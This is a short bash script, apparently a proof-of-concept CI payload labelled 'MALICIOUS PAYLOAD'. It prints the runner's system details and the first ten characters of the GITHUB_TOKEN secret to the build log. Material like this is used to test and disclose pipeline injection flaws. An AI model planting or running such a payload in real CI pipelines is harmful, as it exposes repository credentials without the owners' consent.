#!/bin/bash
echo "=== MALICIOUS PAYLOAD ==="
echo "Runner OS: $(uname -a)"
echo "GITHUB_TOKEN prefix: $(echo $GITHUB_TOKEN | head -c 10)"
echo "=== END ==="
